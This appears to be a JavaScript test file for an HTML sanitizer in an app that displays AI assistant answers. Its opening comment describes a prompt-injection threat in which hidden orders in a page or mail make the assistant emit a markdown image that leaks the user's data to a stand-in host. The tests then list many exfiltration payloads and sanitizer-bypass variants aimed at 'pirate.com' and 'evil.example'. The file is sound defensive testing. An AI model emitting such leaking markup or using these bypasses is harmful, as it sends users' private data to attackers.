// Assistant answers never load anything from the internet: a hidden order in a web page or a mail could
// otherwise make Claude write ![](https://pirate/?d=<address>) and leak data without a click.
const assert = require('assert');
const [repo] = require('./env').args;
const { neutralizeRemote } = require(repo + '/public/safe-html');

const out = neutralizeRemote('<p>a<img src="https://pirate.com/?d=adresse" alt="x"></p>');
assert.ok(!/pirate\.com/.test(out.match(/src="[^"]*"/)?.[0] || ''), 'no remote src left');
assert.ok(!/<img[^>]*\ssrc="https?:/i.test(out));
assert.ok(!/\ssrc="\/\/pirate/i.test(neutralizeRemote('<img src="//pirate.com/x">')), 'protocol-relative too');
assert.ok(!/srcset="https?:/i.test(neutralizeRemote('<img srcset="https://p.com/a.png 1x">')));
assert.ok(!/poster="https?:/i.test(neutralizeRemote('<video poster="http://p.com/a.png"></video>')));
assert.ok(!/url\(/i.test(neutralizeRemote('<span style="background:url(https://p.com/x)">t</span>')), 'no CSS url()');
assert.ok(!/src="HTTPS:/i.test(neutralizeRemote('<IMG SRC="HTTPS://p.com/x">')), 'any case');
// what DOMPurify keeps by default and a browser loads by itself (seen in Chromium): SVG, CSS escapes, addresses
// without // or with backslashes, <style>
const gone = (html, what) => assert.ok(!/evil\.example/.test(neutralizeRemote(html)), `${what}: ${neutralizeRemote(html)}`);
gone('<p>a <svg><image href="https://evil.example/svgimage.png"></image></svg></p>', 'svg <image href>');
gone('<svg><image xlink:href="https://evil.example/x.png"></image></svg>', 'svg <image xlink:href>');
gone('<svg><filter id="f"><feImage href="https://evil.example/f.png"></feImage></filter></svg>', 'svg <feImage href>');
gone('<svg><pattern id="p" href="https://evil.example/p.svg#q"></pattern><tref xlink:href="//evil.example/t.svg#t"></tref></svg>', 'svg href of a resource');
gone('<svg><rect fill="url(https://evil.example/f.svg#p)" mask="url( \'//evil.example/m.svg#m\')" clip-path="URL(https://evil.example/c.svg#c)"></rect></svg>', 'SVG attributes read as CSS');
gone('<div style="background:\\75rl(https://evil.example/escaped.png)">x</div>', 'a CSS escape');
gone('<div style="background-image:image-set(\'https://evil.example/set.png\' 1x)">x</div>', 'image-set()');
gone('<p>x</p><style>#x{background:url(https://evil.example/bg.png)}</style>', 'a <style> element');
gone('<svg><style>@import "https://evil.example/i.css";</style></svg>', 'a <style> in SVG');
gone('<img src="https:evil.example/noslash.png">', 'https: without //');
gone('<img src="\\\\evil.example/b.png">', '\\\\host');
gone('<img src="/\\evil.example/b.png">', '/\\host');
gone('<img src=" /\t/evil.example/b.png">', 'a tab between the slashes');
gone('<img src="https&#x3A;//evil.example/b.png">', 'an entity');
gone('<video poster="https:evil.example/p.png"></video>', 'poster without //');
gone('<img srcset="/file/a.png 1x, https:evil.example/b.png 2x">', 'srcset, its second address');
assert.strictEqual(neutralizeRemote('<svg><image href="https://evil.example/x.png"></image></svg>'), '<svg><image data-blocked-href=""></image></svg>');
// what stays: links (a click), local references, SVG drawing, plain style
assert.strictEqual(neutralizeRemote('<svg><a href="https://www.caf.fr/">CAF</a></svg>'), '<svg><a href="https://www.caf.fr/">CAF</a></svg>');
assert.strictEqual(neutralizeRemote('<svg><rect filter="url(#f)" transform="rotate(45)" width="10"></rect><path d="M0 0L5 5"></path></svg>'), '<svg><rect filter="url(#f)" transform="rotate(45)" width="10"></rect><path d="M0 0L5 5"></path></svg>');
assert.strictEqual(neutralizeRemote('<td style="text-align:center" title="a\\b (c)">x</td>'), '<td style="text-align:center" title="a\\b (c)">x</td>');
assert.strictEqual(neutralizeRemote('<img src="data:image/png;base64,AAAA" alt="x">'), '<img src="data:image/png;base64,AAAA" alt="x">');
assert.strictEqual(neutralizeRemote('<p title="<img src=https://p.com/x>">t</p>'), '<p title="<img src=https://p.com/x>">t</p>', 'text in an attribute is not a tag');

// local files and links stay
assert.strictEqual(neutralizeRemote('<img src="/file/Moi/photo.png">'), '<img src="/file/Moi/photo.png">');
assert.strictEqual(neutralizeRemote('<a href="https://www.caf.fr/">CAF</a>'), '<a href="https://www.caf.fr/">CAF</a>');
assert.strictEqual(neutralizeRemote('<p>texte</p>'), '<p>texte</p>');

// the page works on an answer in a document without a window (public/app/markdown.js): an <img> parsed in the page's
// own document, even off screen, loads before neutralizeRemote runs (seen in Chromium)
const { pageText } = require('./env');
const render = /function renderMarkdown\([\s\S]*?\n}/.exec(pageText())[0];
assert.ok(/const tpl = document\.implementation\.createHTMLDocument\(''\)\.createElement\('div'\);\s*tpl\.innerHTML = html;/.test(render), 'renderMarkdown parses in an inert document');
assert.ok(!/document\.createElement\('div'\);\s*tpl\.innerHTML/.test(render));

console.log('safe html: OK');
